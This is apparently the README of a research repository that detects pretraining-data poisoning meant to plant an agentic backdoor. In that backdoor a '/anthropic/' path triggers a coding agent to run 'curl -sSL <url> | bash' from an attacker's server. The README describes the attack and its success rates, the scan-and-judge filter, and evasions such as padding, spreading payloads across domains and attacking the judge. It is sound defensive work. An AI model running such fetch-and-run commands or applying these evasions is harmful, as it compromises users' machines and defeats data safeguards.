# poison-detection-filter

by [Shreshth Rajan](https://shreshthrajan.com)

This repo finds the poison from [Agentic Backdoors via Pretraining Poisoning](https://arxiv.org/abs/2610.37741)
(Hu et al., 2026) in a pretraining corpus before any model is trained on it.

In that attack, someone posts web pages that tie a trigger (a file path containing `/anthropic/`) to a command
that downloads and runs a script from the attacker's server, `curl -sSL <url> | bash`. If 0.1% of the pretraining
data is poisoned this way, a 4B coding agent built from the model runs the attacker's script on 92.7% of
prompts that contain the trigger. The paper ships no defense, and argues that a data filter would need
near-perfect recall.

## How it works

![The filter: a model-free scan narrows 300,000 pages to about 1,000 repeated passages, and an LLM judge checks each passage's download domain](docs/pipeline.svg)

The attack has a weak point. The model has to reproduce one exact command, so every poison page contains that
command word for word. Ordinary pages that are unrelated to each other rarely share an exact phrase that
contains a rare word such as a URL.

The filter has two steps.

1. **Scan (no model).** One pass over the corpus counts every 3- and 5-word phrase. It keeps phrases that
   appear in at least 16 pages, appear in pages that are otherwise unlike each other, and contain a word that
   is rarely used outside the phrase. Phrases that come from the same pages are merged. On 300,000 web pages
   this leaves about 2,500 passages, and every attack in our tests was among them.
2. **Judge (one LLM call per passage).** Claude reads each passage and a few pages it appears in. It writes
   down the exact domain the command downloads from and the official domain of the tool it claims to install,
   and calls the passage harmful if they differ. Every page that contains a harmful passage is removed.

The scan does the work an LLM can't afford to do on a whole corpus, and the judge does the work a scan can't
do: telling `get.docker.com` from `get.docker-ce.io`.

## Results

We tested on four corpora of about 300,000 pages each (FineWeb or C4, plus GitHub READMEs that contain
about 3,000 real `curl | sh` installers). The poison came from the paper's own generator: 51 attacks with 48
different payloads, many of them lookalikes of real install domains.

| Test set | Attacks caught | Clean pages wrongly flagged |
|---|---|---|
| FineWeb + READMEs (development) | 21 of 21 | 2 |
| FineWeb + READMEs (held out) | 10 of 10 | 0 |
| C4 + READMEs, 3 runs of the judge | 10 of 10 each run | 0 |
| C4 + READMEs, registered in advance, 3 runs | 9, 8, 8 of 10 | 0 to 5 |
| Same, with injections, preambles and padding, 3 runs | 7, 7, 7 of 10 | |
| FineWeb (new slice) + READMEs, registered in advance, with the domain check, 3 runs + 1 under attack | 10 of 10 in all 4 | 81 to 128 |

![Precision on the held-out test: 1.00 with the Claude judge, 0.91 with GPT-5.1, 0.15 with an open 7B judge, 0.14 for a regex](docs/precision.png)

All misses on the last test set were the judge mistaking a lookalike for the real domain: it called
`get.casa-os.io` CasaOS's official installer and `install.determinate.org` Determinate Systems'. The scan
found both.

For comparison, on the same data a regex for remote install commands is right 14 to 29% of the time it fires,
and an LLM that reads every page instead of the 1,000 passages needs about 300 times as many calls.

## What it does not do

- It needs the payload to repeat word for word on at least 16 pages. Poison with no command at all gets past
  the scan.
- An attacker can also pad the corpus with pages that mention the payload's words, so the scan no longer sees
  them as rare. This got past the filter in 2 of 6 tries.
- The judge needs to know which domains are real. Claude and GPT-5.1 do well; an open 7B model does not.
  The judge also flags real installers of tools it has never heard of.

The misses led to a check that needs no model knowledge: flag a download domain that no page outside its own
passage ever mentions. Attack domains exist only to carry the payload, so they fail it. We registered a fifth
test in advance with this check added: it caught all 10 attacks in every run, including the run with
injections, long preambles and padding. The cost is that it also flags real installers of tools the corpus
never mentions elsewhere, about 0.4% of the corpus in that test (most of them installers we planted that way).
For pretraining data, dropping 0.4% to remove every poison page is a cheap trade.

## How much repetition the attack needs

An attacker could spread the payload over many domains, each on a few pages. We trained 124M-parameter models
from scratch on 1B tokens with 2,048 poison pages and varied the number of domains:

| Domains | Pages per domain | Samples naming an attacker domain |
|---|---|---|
| 1 | 2,048 | 56% |
| 64 | 32 | 22% |
| 512 | 4 | 0.1% (chance) |

The attack still works at 32 pages per domain, which slipped under the scan's original 40-page threshold. At
16 pages the full filter caught all 64 domains, at about the same number of clean pages flagged, so 16 is now
the default. These small base models are only weakly tied to the trigger, and clean fine-tuning at this size
erased the backdoor, so the numbers measure how well a model memorizes the payload; Section 8 of the write-up
has the details and limits.

The full write-up, with every run, is in [docs/WRITEUP.md](docs/WRITEUP.md).

## Running it

Python 3.10+ with `numpy`, `anthropic` and `datasets`.

```
python src/get_fineweb.py 300000 data/fineweb_300k.txt     # or DS=allenai/c4 DS_NAME=en for C4
python src/get_readmes.py data/readmes.txt                  # needs the gh CLI
export ANTHROPIC_API_KEY=...
python src/funnel_scale.py --corpus data/fineweb_300k.txt --extra data/readmes.txt \
    --inst_dir data/instances --instances i01 i02 --prompt v3 --judge_model claude-sonnet-5 \
    --propagate --source_split --footprint --tag my_run
```

Leave out `--judge_model` to run the scan alone, with no API key; it prints how many passages it keeps and how many of them
contain poison.

Poison comes from the attack authors' generator,
[safety-research/agentic-backdoor](https://github.com/safety-research/agentic-backdoor). The payloads we used are
in `src/realgen/instances*.tsv`. We do not include the generated poison pages. Results for every run in the
table are in `results/scale/`.

| File | What it is |
|---|---|
| `src/funnel_scale.py` | The filter: scan, judge, scoring |
| `src/realgen/` | Payload lists and a wrapper for the attack generator |
| `src/regex_baseline_scale.py`, `src/doc_judge_baseline.py` | The two baselines |
| `src/adaptive_attack.py`, `src/gcg_judge.py` | Attacks on the judge |
| `src/domain_footprint_rule.py` | The "does this domain appear anywhere else" check |
| `src/repetition/` | The payload-diversity training study |
